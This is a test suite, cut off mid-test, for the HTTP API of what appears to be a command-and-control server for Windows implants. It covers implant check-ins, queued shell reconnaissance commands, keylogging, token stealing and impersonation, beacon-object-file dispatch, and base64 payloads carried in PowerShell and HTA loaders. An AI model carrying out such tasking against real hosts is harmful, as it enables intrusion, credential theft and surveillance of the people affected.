require "./spec_helper"
require "./wire_frames"
require "./bof_coff_fixture"
require "./dotnet_pe_fixture"

def api_client
  HTTP::Client.new("127.0.0.1", port: Halite::TEST_PORT, tls: false)
end

def auth_headers
  HTTP::Headers{"Authorization" => "Bearer #{Halite::TEST_TOKEN}", "Content-Type" => "application/json"}
end

# Hex SHA256, mirroring Store#create_bof's server-side computation (no
# OpenSSL::Digest.hexdigest class helper in this Crystal version).
def sha256_hex(bytes : Bytes) : String
  digest = OpenSSL::Digest.new("SHA256")
  digest.update(bytes)
  digest.hexfinal
end

# Polls a payload record until the async build reports ready/failed. Real
# toolchain builds (spec_helper uses the repo implant tree when mingw is
# present) take seconds; stub builds are instant.
def wait_for_payload(client, headers, payload_id : Int64)
  deadline = Time.utc + (Halite.stub_implant? ? 5.seconds : 120.seconds)
  loop do
    response = client.get("/api/v1/payloads/#{payload_id}", headers)
    payload = JSON.parse(response.body)["payload"]
    status = payload["status"].as_s
    return payload if status == "ready" || status == "failed"
    if Time.utc > deadline
      fail "payload #{payload_id} never finished building (last status: #{status})"
    end
    sleep 20.milliseconds
  end
end

# Reads the machine type out of a PE image header (0x8664 = x86-64,
# 0x014c = i386): e_lfanew at 0x3C points at the NT headers, the machine
# word sits 4 bytes past the "PE\0\0" signature. Little-endian throughout.
def pe_machine(body : String) : UInt16
  bytes = body.to_slice
  le32 = ->(at : Int32) {
    bytes[at].to_u32 | bytes[at + 1].to_u32 << 8 |
    bytes[at + 2].to_u32 << 16 | bytes[at + 3].to_u32 << 24
  }
  lfanew = le32.call(0x3C).to_i
  le16 = ->(at : Int32) { bytes[at].to_u16 | bytes[at + 1].to_u16 << 8 }
  le16.call(lfanew + 4)
end

# Pulls the base64-embedded PIC blob back out of a loader artifact. The blob
# rides in the literal here-string following FromBase64String: the first
# here-string in a ps1 loader carries the C# reflective-engine source, and
# the hta wrapper carries the whole (entity-escaped) ps1 script in a
# textarea - the base64 lines themselves need no escaping.
def loader_payload(script : String) : String
  lines = script.split("\r\n")
  start = lines.index(&.includes?("FromBase64String")).not_nil!
  stop = start + 1
  while !lines[stop].starts_with?("'@")
    stop += 1
  end
  Base64.decode_string(String.build { |io| lines[(start + 1)...stop].each { |line| io << line } })
end

# Asserts a downloaded payload artifact: a PE image for the requested arch
# when the specs compiled the real implant tree, or the stub tree's compiler
# fingerprint otherwise.
def assert_payload_artifact(client, headers, payload_id : Int64, arch : String)
  response = client.get("/api/v1/payloads/#{payload_id}/download", headers)
  response.status_code.should eq 200
  body = response.body
  if Halite.stub_implant?
    body.should contain(arch == "x86" ? "i686-w64-mingw32-gcc" : "x86_64-w64-mingw32-gcc")
  else
    body[0, 2].should eq "MZ"
    pe_machine(body).should eq(arch == "x86" ? 0x014c_u16 : 0x8664_u16)
  end
  response
end

# NOTE: Crystal's one-shot HTTP::Client class methods (HTTP::Client.get /
# .post / .delete / ...) MUTATE the headers object passed to them: they add
# "Connection: close" in place. Always pass headers.dup to a one-shot call,
# or a later request on the shared client will send Connection: close, the
# server drops the keep-alive connection after that response, and the next
# shared request dies with IO::EOFError.

describe "Halite HTTP API" do
  base_url = "http://127.0.0.1:#{Halite::TEST_PORT}"

  it "serves health without auth" do
    response = HTTP::Client.get("#{base_url}/api/v1/health")
    response.status_code.should eq 200
    JSON.parse(response.body)["status"].as_s.should eq "ok"
  end

  it "requires a token for agent endpoints" do
    response = HTTP::Client.get("#{base_url}/api/v1/agents")
    response.status_code.should eq 401
    JSON.parse(response.body)["error"].as_s.should eq "unauthorized"
  end

  it "runs the full implant check-in flow" do
    client = api_client
    headers = auth_headers

    # Agents are created by implant registration (first check-in with a
    # server-built payload — see the registration specs below); this spec
    # exercises the keyed check-in mechanics, so it provisions directly.
    agent = Halite.provision_agent("implant-test")
    agent_id = agent.id
    key = agent.key

    # Provisioned but not yet connected: the record has no identity and no
    # seen timestamps until the implant's first check-in.
    response = client.get("/api/v1/agents/#{agent_id}", headers)
    response.status_code.should eq 200
    pending = JSON.parse(response.body)["agent"]
    pending["first_seen"].raw.should be_nil
    pending["last_seen"].raw.should be_nil
    pending["hostname"].raw.should be_nil

    # Operator queues a shell task.
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"shell","args":{"command":"whoami"}}))
    response.status_code.should eq 201
    task_id = JSON.parse(response.body)["task"]["id"].as_i64

    # Implant checks in: task is dispatched, sleep config returned. The
    # first check-in carries the identity block, which initializes the
    # agent record (hostname, username, process info, ...).
    # (Quadruple backslashes: %(...) eats one level, JSON needs another —
    # the implant really does send Windows paths like this.)
    identity = %({"hostname":"WS-TEST-PC","username":"op","os":"Windows 10 Pro 10.0.19045","arch":"x64","pid":4242,"ppid":1112,"exe":"C:\\\\Users\\\\op\\\\Downloads\\\\geode.exe","uptime_seconds":3600})
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, os_info: JSON.parse(identity)))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    info.sleep.should eq 30
    info.jitter.should eq 20
    info.tasks.size.should eq 1
    dispatched = parse_task_record(info.tasks[0])
    dispatched.id.should eq task_id
    dispatched.type.should eq "shell"
    dispatched.path.should eq "whoami" # the shell command rides TK_PATH

    # Implant reports the result.
    result = JSON.parse(%({"task_id":#{task_id},"status":"done","exit_code":0,"stdout":"DOMAIN\\\\user\\r\\n","stderr":""}))
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: [result]))
    response.status_code.should eq 200

    # Operator sees the finished task with its result.
    response = client.get("/api/v1/tasks/#{task_id}", headers)
    response.status_code.should eq 200
    detail = JSON.parse(response.body)
    detail["task"]["status"].as_s.should eq "done"
    detail["result"]["stdout"].as_s.should contain "user"
    detail["result"]["exit_code"].as_i.should eq 0

    # That first check-in initialized the record.
    response = client.get("/api/v1/agents/#{agent_id}", headers)
    response.status_code.should eq 200
    agent_detail = JSON.parse(response.body)["agent"]
    agent_detail["first_seen"].raw.should_not be_nil
    agent_detail["last_seen"].as_s.should_not be_empty
    agent_detail["hostname"].as_s.should eq "WS-TEST-PC"
    agent_detail["username"].as_s.should eq "op"
    agent_detail["os_info"]["pid"].as_i.should eq 4242
    agent_detail["os_info"]["exe"].as_s.should contain "geode.exe"
    agent_detail["pending_tasks"].as_i.should eq 0

    # Bad key is rejected (the RS_ERROR frame carries the reason).
    response = client.post("/api/v1/implant/checkin", implant_headers("nope"),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 401
    parse_implant_reply(response.body).error.should eq "bad agent key"

    # Unknown agent is a 404 (its error frame survives the re-render).
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: "deadbeefdeadbeef"))
    response.status_code.should eq 404
    parse_implant_reply(response.body).error.should eq "unknown agent"

    # Manual agent creation is gone: the path still exists (GET) but POST
    # no longer matches — 405. One-shot client with duped headers — an
    # unread request body on an unmatched route makes the server close the
    # connection (see file header).
    response = HTTP::Client.post("#{base_url}/api/v1/agents", headers.dup,
      %({"name":"manual"}))
    response.status_code.should eq 405
  end

  it "records the persistent session state of check-in tasks" do
    client = api_client
    headers = auth_headers

    agent = Halite.provision_agent("session-test")
    agent_id = agent.id
    key = agent.key

    # The operator queues ps / enum_dir / cd tasks (bodies built
    # programmatically: Windows paths need careful JSON escaping).
    queue_task = ->(type : String, args : Hash(String, JSON::Any)) {
      body = JSON::Any.new({
        "type" => JSON::Any.new(type),
        "args" => JSON::Any.new(args),
      }).to_json
      response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, body)
      response.status_code.should eq 201
      JSON.parse(response.body)["task"]["id"].as_i64
    }
    ps_id = queue_task.call("ps", {} of String => JSON::Any)
    dir_id = queue_task.call("enum_dir", {"path" => JSON::Any.new("C:\\Users\\op")})
    cd_id = queue_task.call("cd", {"path" => JSON::Any.new("C:\\Users\\op\\Documents")})

    # Implant checks in: all three dispatch (the console transcript gains
    # a dispatch line for each).
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    parse_implant_reply(response.body).tasks.size.should eq 3

    # Implant reports the results.
    listing = JSON::Any.new({
      "path"    => JSON::Any.new("C:\\Users\\op"),
      "entries" => JSON::Any.new([] of JSON::Any),
    })
    done_result = ->(task_id : Int64, stdout : String) {
      JSON::Any.new({
        "task_id"   => JSON::Any.new(task_id),
        "status"    => JSON::Any.new("done"),
        "exit_code" => JSON::Any.new(0_i64),
        "stdout"    => JSON::Any.new(stdout),
        "stderr"    => JSON::Any.new(""),
      })
    }
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: [
        done_result.call(ps_id, "1\t2\texplorer.exe"),
        done_result.call(dir_id, listing.to_json),
        done_result.call(cd_id, ""),
      ]))
    response.status_code.should eq 200

    # The session record reflects the whole exchange: 3 dispatch + 3 result
    # console lines, the ps snapshot, the listing, and the cd working
    # directory.
    response = client.get("/api/v1/agents/#{agent_id}/session", headers)
    response.status_code.should eq 200
    session = JSON.parse(response.body)
    session["agent_id"].as_s.should eq agent_id
    session["cwd"].as_s.should eq "C:\\Users\\op\\Documents"

    console = session["console"].as_a
    console.size.should eq 6
    texts = console.map(&.["text"].as_s)
    texts.count { |text| text.starts_with?("dispatched task #") }.should eq 3
    texts.any? { |text| text.includes?("explorer.exe") }.should be_true
    # The enum_dir result line is the one-line summary, not the raw JSON.
    texts.any? { |text| text.includes?("enum_dir: 0 entries at C:\\Users\\op") }.should be_true

    session["process"]["stdout"].as_s.should eq "1\t2\texplorer.exe"
    session["process"]["task_id"].as_i64.should eq ps_id

    listings = session["listings"].as_a
    listings.size.should eq 1
    listings[0]["path"].as_s.should eq "C:\\Users\\op"
    listings[0]["task_id"].as_i64.should eq dir_id
    JSON.parse(listings[0]["listing"].as_s)["path"].as_s.should eq "C:\\Users\\op"

    # Unknown agents are a 404.
    response = client.get("/api/v1/agents/deadbeefdeadbeef/session", headers)
    response.status_code.should eq 404
  end

  it "validates task creation" do
    client = api_client
    headers = auth_headers

    agent_id = Halite.provision_agent("validation-agent").id

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"bogus"}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"shell"}))
    response.status_code.should eq 201

    # keylog: action is required and validated; interval/max are optional
    # positive integers (400 at creation, not a dispatched-then-failed task).
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"keylog"}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"keylog","args":{"action":"bogus"}}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"keylog","args":{"action":"start","interval":0}}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"keylog","args":{"action":"stop","max":"big"}}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"keylog","args":{"action":"start","interval":60,"max":1048576}}))
    response.status_code.should eq 201

    # token: action is required and validated; steal takes an optional
    # positive pid + string label, impersonate a 1-based vault slot
    # (400 at creation, not a dispatched-then-failed task).
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token"}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"bogus"}}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"impersonate"}}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"impersonate","slot":0}}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"impersonate","slot":17}}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"steal","pid":0}}))
    response.status_code.should eq 400

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"steal","label":42}}))
    response.status_code.should eq 400

    # Valid shapes: bare steal, steal with pid+label, impersonate,
    # restore, list.
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"steal"}}))
    response.status_code.should eq 201

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"steal","pid":1234,"label":"domain admin"}}))
    response.status_code.should eq 201

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"impersonate","slot":1}}))
    response.status_code.should eq 201

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"restore"}}))
    response.status_code.should eq 201

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers, %({"type":"token","args":{"action":"list"}}))
    response.status_code.should eq 201

    response = client.get("/api/v1/agents/nope/tasks", headers)
    # Tasks for an unknown agent are simply empty (agent checked at creation).
    response.status_code.should eq 200
    JSON.parse(response.body)["tasks"].as_a.should be_empty
  end

  it "validates TimeLoop creation" do
    client = api_client
    headers = auth_headers

    agent_id = Halite.provision_agent("loop-validation-agent").id

    # type is required and must be known
    response = client.post("/api/v1/agents/#{agent_id}/loops", headers, %({"count":3}))
    response.status_code.should eq 400
    response = client.post("/api/v1/agents/#{agent_id}/loops", headers, %({"type":"bogus","count":3}))
    response.status_code.should eq 400

    # count is required, >= 1, and capped
    response = client.post("/api/v1/agents/#{agent_id}/loops", headers, %({"type":"shell"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/agents/#{agent_id}/loops", headers, %({"type":"shell","count":0}))
    response.status_code.should eq 400
    response = client.post("/api/v1/agents/#{agent_id}/loops", headers, %({"type":"shell","count":999999}))
    response.status_code.should eq 400

    # interval_sec must be a non-negative integer
    response = client.post("/api/v1/agents/#{agent_id}/loops", headers, %({"type":"shell","count":2,"interval_sec":-1}))
    response.status_code.should eq 400
    response = client.post("/api/v1/agents/#{agent_id}/loops", headers, %({"type":"shell","count":2,"interval_sec":"x"}))
    response.status_code.should eq 400

    # the inner task is validated exactly like a direct task
    response = client.post("/api/v1/agents/#{agent_id}/loops", headers, %({"type":"keylog","count":2}))
    response.status_code.should eq 400

    # unknown agent -> 404
    response = client.post("/api/v1/agents/nope/loops", headers, %({"type":"shell","count":2}))
    response.status_code.should eq 404
  end

  it "runs TimeLoops end to end (burst, cadence, stop)" do
    client = api_client
    headers = auth_headers

    # --- burst: interval_sec 0 queues every iteration at once ------------
    burst_agent = Halite.provision_agent("loop-burst-agent")
    response = client.post("/api/v1/agents/#{burst_agent.id}/loops", headers,
      %({"type":"shell","args":{"command":"whoami"},"count":3,"interval_sec":0}))
    response.status_code.should eq 201
    loop_obj = JSON.parse(response.body)["loop"]
    loop_obj["iteration"].as_i.should eq 3
    loop_obj["status"].as_s.should eq "done"

    # Each iteration is an ordinary task tagged args.loop = {id, iteration,
    # total} (1-based iteration); the stored loop args stay clean.
    tasks = JSON.parse(client.get("/api/v1/agents/#{burst_agent.id}/tasks", headers).body)["tasks"].as_a
    tasks.size.should eq 3
    # The tasks endpoint lists newest first; reverse for iteration order.
    tasks.reverse.each_with_index do |task, i|
      task["type"].as_s.should eq "shell"
      tag = task["args"]["loop"]
      tag["id"].as_i64.should eq loop_obj["id"].as_i64
      tag["iteration"].as_i.should eq i + 1
      tag["total"].as_i.should eq 3
    end

    # --- cadence: the scheduler fiber enqueues later iterations ----------
    cadence_agent = Halite.provision_agent("loop-cadence-agent")
    response = client.post("/api/v1/agents/#{cadence_agent.id}/loops", headers,
      %({"type":"shell","args":{"command":"whoami"},"count":3,"interval_sec":1}))
    response.status_code.should eq 201
    cadence_loop = JSON.parse(response.body)["loop"]
    cadence_loop["iteration"].as_i.should eq 1
    cadence_loop["status"].as_s.should eq "active"

    # Iteration 1 rode the POST; the scheduler (1s tick) enqueues the rest
    # at the fixed cadence. Poll until the loop reports done.
    deadline = Time.utc + 15.seconds
    listed = JSON::Any.new({} of String => JSON::Any)
    until listed["status"]?.try &.as_s? == "done" && listed["iteration"]?.try &.as_i? == 3
      body = JSON.parse(client.get("/api/v1/loops?agent_id=#{cadence_agent.id}", headers).body)
      listed = body["loops"].as_a.first
      fail "loop never finished (last: #{listed})" if Time.utc > deadline
      sleep 250.milliseconds
    end

    # All three iterations dispatch as ordinary shell tasks: the args.loop
    # tag is server-side bookkeeping and never rides the wire (wire.cr
    # task_record only writes the keys the task type consumes).
    response = client.post("/api/v1/implant/checkin", implant_headers(cadence_agent.key),
      implant_checkin_body(agent_id: cadence_agent.id))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    info.tasks.size.should eq 3
    info.tasks.each do |rec|
      dispatched = parse_task_record(rec)
      dispatched.type.should eq "shell"
      dispatched.path.should eq "whoami"
    end

    # --- stop: no further iterations; enqueued ones stay -----------------
    stop_agent = Halite.provision_agent("loop-stop-agent")
    response = client.post("/api/v1/agents/#{stop_agent.id}/loops", headers,
      %({"type":"shell","args":{"command":"net config workstation"},"count":5,"interval_sec":60}))
    response.status_code.should eq 201
    stop_loop = JSON.parse(response.body)["loop"]
    stop_loop["iteration"].as_i.should eq 1
    response = client.delete("/api/v1/loops/#{stop_loop["id"].as_i64}", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["loop"]["status"].as_s.should eq "stopped"

    # A tick passes; the stopped loop gains no iterations, and its already
    # enqueued one stays in the task queue.
    sleep 1.5.seconds
    listed = JSON.parse(client.get("/api/v1/loops?agent_id=#{stop_agent.id}", headers).body)["loops"].as_a.first
    listed["status"].as_s.should eq "stopped"
    listed["iteration"].as_i.should eq 1
    tasks = JSON.parse(client.get("/api/v1/agents/#{stop_agent.id}/tasks", headers).body)["tasks"].as_a
    tasks.size.should eq 1

    # Unknown loop -> 404.
    response = client.delete("/api/v1/loops/999999", headers)
    response.status_code.should eq 404
  end

  it "runs a keylog task end to end, including late auto-flush deltas" do
    client = api_client
    headers = auth_headers

    agent = Halite.provision_agent("keylog-agent")
    agent_id = agent.id
    key = agent.key

    # Operator starts a capture with an auto-flush interval and a buffer cap.
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"keylog","args":{"action":"start","interval":60,"max":131072}}))
    response.status_code.should eq 201
    task_id = JSON.parse(response.body)["task"]["id"].as_i64

    # Implant checks in: the task dispatches and the args ride the reused
    # wire slots — action in TK_PATH, interval in TK_SECONDS, the buffer
    # cap in TK_QUALITY (docs/protocol.md "Task types").
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    info.tasks.size.should eq 1
    dispatched = parse_task_record(info.tasks[0])
    dispatched.id.should eq task_id
    dispatched.type.should eq "keylog"
    dispatched.path.should eq "start"
    dispatched.seconds.should eq 60_u32
    dispatched.quality.should eq 131072_u32

    # The start result confirms the session.
    result = JSON.parse(%({"task_id":#{task_id},"status":"done","exit_code":0,"stdout":"keylog active (hook), flushing every 60 seconds","stderr":""}))
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: [result]))
    response.status_code.should eq 200
    detail = JSON.parse(client.get("/api/v1/tasks/#{task_id}", headers).body)
    detail["task"]["status"].as_s.should eq "done"
    detail["result"]["stdout"].as_s.should contain "keylog active"

    # Auto-flush: each delta rides the START task's id as another result
    # (the task row stays done; the latest result wins).
    delta = JSON.parse(%({"task_id":#{task_id},"status":"done","exit_code":0,"stdout":"a\\r\\n{CTRL}+c\\r\\n","stderr":""}))
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: [delta]))
    response.status_code.should eq 200
    detail = JSON.parse(client.get("/api/v1/tasks/#{task_id}", headers).body)
    detail["task"]["status"].as_s.should eq "done"
    detail["result"]["stdout"].as_s.should contain "{CTRL}+c"
  end

  it "manages bofs (CRUD)" do
    client = api_client
    headers = auth_headers

    # A minimal synthetic "object" — the CRUD layer never parses it.
    blob = Bytes[0x4d, 0x5a | 0x90] + Bytes.new(64) { |i| i.to_u8 }
    b64 = Base64.strict_encode(blob)

    # Create: metadata comes back (sha256 computed server-side over the
    # exact stored bytes); the raw bytes never ride the JSON.
    response = client.post("/api/v1/bofs", headers,
      %({"name":"spec-bof-crud","data_b64":"#{b64}"}))
    response.status_code.should eq 201
    bof = JSON.parse(response.body)["bof"]
    bof_id = bof["id"].as_i64
    bof["name"].as_s.should eq "spec-bof-crud"
    bof["size"].as_i.should eq blob.bytesize
    bof["sha256"].as_s.should eq sha256_hex(blob)
    bof["created_at"].as_s.should_not be_empty
    bof.as_h.has_key?("bytes").should be_false

    # Duplicate names are rejected (strict 409, webhook precedent).
    response = client.post("/api/v1/bofs", headers,
      %({"name":"spec-bof-crud","data_b64":"#{b64}"}))
    response.status_code.should eq 409

    # The same bytes under a DIFFERENT name are fine (sha256 dedupe was
    # deliberately not added — see the route comment).
    response = client.post("/api/v1/bofs", headers,
      %({"name":"spec-bof-clone","data_b64":"#{b64}"}))
    response.status_code.should eq 201
    JSON.parse(response.body)["bof"]["sha256"].as_s
      .should eq sha256_hex(blob)
    clone_id = JSON.parse(response.body)["bof"]["id"].as_i64

    # Validation: bad base64, empty object, oversized object, missing name.
    response = client.post("/api/v1/bofs", headers, %({"name":"x","data_b64":"not-base64!!"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/bofs", headers, %({"name":"x","data_b64":""}))
    response.status_code.should eq 400
    response = client.post("/api/v1/bofs", headers, %({"data_b64":"AA=="}))
    response.status_code.should eq 400
    big = Base64.strict_encode(Bytes.new(1024 * 1024 + 1))
    response = client.post("/api/v1/bofs", headers,
      %({"name":"x","data_b64":"#{big}"}))
    response.status_code.should eq 400

    # Listing carries metadata only, ordered by name.
    response = client.get("/api/v1/bofs", headers)
    response.status_code.should eq 200
    listed = JSON.parse(response.body)["bofs"].as_a
      .select { |b| ["spec-bof-crud", "spec-bof-clone"].includes?(b["name"].as_s) }
    listed.size.should eq 2
    listed.each do |b|
      b.as_h.has_key?("bytes").should be_false
      b.as_h.has_key?("sha256").should be_true
    end

    # Detail, download (with the payload-style disposition and the ?token=
    # fallback scripts use) and delete.
    response = client.get("/api/v1/bofs/#{bof_id}", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["bof"]["name"].as_s.should eq "spec-bof-crud"

    response = client.get("/api/v1/bofs/#{bof_id}/download", headers)
    response.status_code.should eq 200
    response.body.to_slice.should eq blob
    response.headers["Content-Disposition"]?.should_not be_nil
    response.headers["Content-Disposition"].should contain "spec-bof-crud"

    response = HTTP::Client.get(
      "http://127.0.0.1:#{Halite::TEST_PORT}/api/v1/bofs/#{bof_id}/download?token=#{Halite::TEST_TOKEN}")
    response.status_code.should eq 200
    response.body.to_slice.should eq blob

    response = client.delete("/api/v1/bofs/#{bof_id}", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["ok"].as_bool.should be_true
    response = client.get("/api/v1/bofs/#{bof_id}", headers)
    response.status_code.should eq 404
    # The task-reference path 404s too: bof_id tasks resolve through the
    # same table (wire.cr), and the row is gone.
    response = client.get("/api/v1/bofs/#{bof_id}/download", headers)
    response.status_code.should eq 404

    # Unknown ids are 404s everywhere.
    response = client.get("/api/v1/bofs/999999", headers)
    response.status_code.should eq 404
    response = client.delete("/api/v1/bofs/999999", headers)
    response.status_code.should eq 404

    client.delete("/api/v1/bofs/#{clone_id}", headers)
  end

  it "serves parsed COFF info for a bof" do
    client = api_client
    headers = auth_headers
    object = BofCoffFixture.object

    response = client.post("/api/v1/bofs", headers,
      %({"name":"spec-bof-info","data_b64":"#{Base64.strict_encode(object)}"}))
    response.status_code.should eq 201
    bof_id = JSON.parse(response.body)["bof"]["id"].as_i64

    response = client.get("/api/v1/bofs/#{bof_id}/info", headers)
    response.status_code.should eq 200
    body = JSON.parse(response.body)
    body["bof"]["id"].as_i64.should eq bof_id
    coff = body["coff"]
    coff["valid"].as_bool.should be_true
    coff["machine"].as_s.should eq "x64"
    coff["machine_raw"].as_i.should eq 0x8664
    coff["loader_supported"].as_bool.should be_true
    coff["has_go_entry"].as_bool.should be_true
    coff["image_size"].as_i.should eq 48
    coff["number_of_sections"].as_i.should eq 2
    coff["sections"][0]["name"].as_s.should eq ".text"
    coff["sections"][0]["layout_offset"].as_i.should eq 0
    coff["sections"][1]["layout_offset"].as_i.should eq 32
    coff["imports"].as_a.size.should eq 1
    coff["imports"][0]["name"].as_s.should eq "Sleep"
    coff["relocations"][0]["type_name"].as_s.should eq "REL32"
    coff["relocations"][0]["symbol"].as_s.should eq "Sleep"
    coff["entry_point"]["name"].as_s.should eq "go"

    # A non-COFF upload still has metadata; its COFF view degrades cleanly.
    response = client.post("/api/v1/bofs", headers,
      %({"name":"spec-bof-info-native","data_b64":"#{Base64.strict_encode(Bytes[0x4d, 0x5a] + Bytes.new(64))}"}))
    response.status_code.should eq 201
    native_id = JSON.parse(response.body)["bof"]["id"].as_i64
    response = client.get("/api/v1/bofs/#{native_id}/info", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["coff"]["valid"].as_bool.should be_false

    # The loader only accepts x64 objects; info says so without rejecting
    # the stored row.
    response = client.post("/api/v1/bofs", headers,
      %({"name":"spec-bof-info-x86","data_b64":"#{Base64.strict_encode(BofCoffFixture.object(0x014c_u16))}"}))
    response.status_code.should eq 201
    x86_id = JSON.parse(response.body)["bof"]["id"].as_i64
    response = client.get("/api/v1/bofs/#{x86_id}/info", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["coff"]["loader_supported"].as_bool.should be_false

    client.delete("/api/v1/bofs/#{bof_id}", headers)
    client.delete("/api/v1/bofs/#{native_id}", headers)
    client.delete("/api/v1/bofs/#{x86_id}", headers)
    response = client.get("/api/v1/bofs/#{bof_id}/info", headers)
    response.status_code.should eq 404
  end

  it "runs a bof task end to end" do
    client = api_client
    headers = auth_headers

    # The object: the real repo sample compiled with mingw when the toolchain
    # is present (this also exercises the `make bof_sample` tooling target),
    # a synthetic blob otherwise.
    object =
      if Halite.stub_implant?
        Bytes[0x01, 0x02, 0x03, 0x04]
      else
        implant_dir = File.expand_path(File.join(__DIR__, "..", "..", "implant"))
        built = Process.run("make", ["bof_sample"],
          output: Process::Redirect::Close, error: Process::Redirect::Close,
          chdir: implant_dir)
        built.success?.should be_true
        path = File.join(implant_dir, "build", "bof_sample.obj")
        buf = Bytes.new(File.size(path))
        File.open(path, "rb") { |file| file.read_fully(buf) }
        buf
      end

    # Upload it under the store API — this is the flow the client's BOFs
    # tab drives.
    response = client.post("/api/v1/bofs", headers,
      %({"name":"spec-bof-e2e","data_b64":"#{Base64.strict_encode(object)}"}))
    response.status_code.should eq 201
    bof_id = JSON.parse(response.body)["bof"]["id"].as_i64

    agent = Halite.provision_agent("bof-agent")
    agent_id = agent.id

    # Creation-time validation: exactly one source, the row must exist.
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{}}))
    response.status_code.should eq 400
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"bof_id":999999}}))
    response.status_code.should eq 400
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"bof_id":#{bof_id},"data_b64":"AA=="}}))
    response.status_code.should eq 400

    # The stored bof_id reference is accepted; argv rides alongside.
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"bof_id":#{bof_id},"args":["-t","spec"]}}))
    response.status_code.should eq 201
    task_id = JSON.parse(response.body)["task"]["id"].as_i64

    # Dispatch: the check-in carries the object's RAW bytes (TK_DATA —
    # resolved from the bofs table at dispatch, the inject precedent) and
    # the argv list (repeated TK_ARG).
    response = client.post("/api/v1/implant/checkin", implant_headers(agent.key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    info.tasks.size.should eq 1
    dispatched = parse_task_record(info.tasks[0])
    dispatched.id.should eq task_id
    dispatched.type.should eq "bof"
    dispatched.data.should eq object
    dispatched.args.should eq ["-t", "spec"]

    # The implant reports the BOF's output as the task result (the real
    # loader captures go()'s printf stream; here the result is simulated).
    result = JSON.parse(%({"task_id":#{task_id},"status":"done","exit_code":0,"stdout":"bof_sample: hello from the BOF ABI v1\\r\\n","stderr":""}))
    response = client.post("/api/v1/implant/checkin", implant_headers(agent.key),
      implant_checkin_body(agent_id: agent_id, results: [result]))
    response.status_code.should eq 200
    detail = JSON.parse(client.get("/api/v1/tasks/#{task_id}", headers).body)
    detail["task"]["status"].as_s.should eq "done"
    detail["result"]["stdout"].as_s.should contain "hello from the BOF ABI"

    client.delete("/api/v1/bofs/#{bof_id}", headers)
  end

  it "carries a bof pack format through validation and dispatch" do
    client = api_client
    headers = auth_headers

    agent = Halite.provision_agent("bof-format-agent")
    agent_id = agent.id
    obj_b64 = Base64.strict_encode(Bytes[0x4d, 0x5a, 0x00, 0x01])

    # Creation-time validation: the format chars are the bof_pack set
    # (z/Z/i/s/b), a non-string is rejected, and the length must match
    # the args count (the implant packs one field per char, so a
    # mismatch would misalign every field - reject it at the door).
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"data_b64":"#{obj_b64}","args":["812"],"format":"iz"}}))
    response.status_code.should eq 400 # length mismatch (2 chars, 1 arg)
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"data_b64":"#{obj_b64}","args":["812"],"format":"ix"}}))
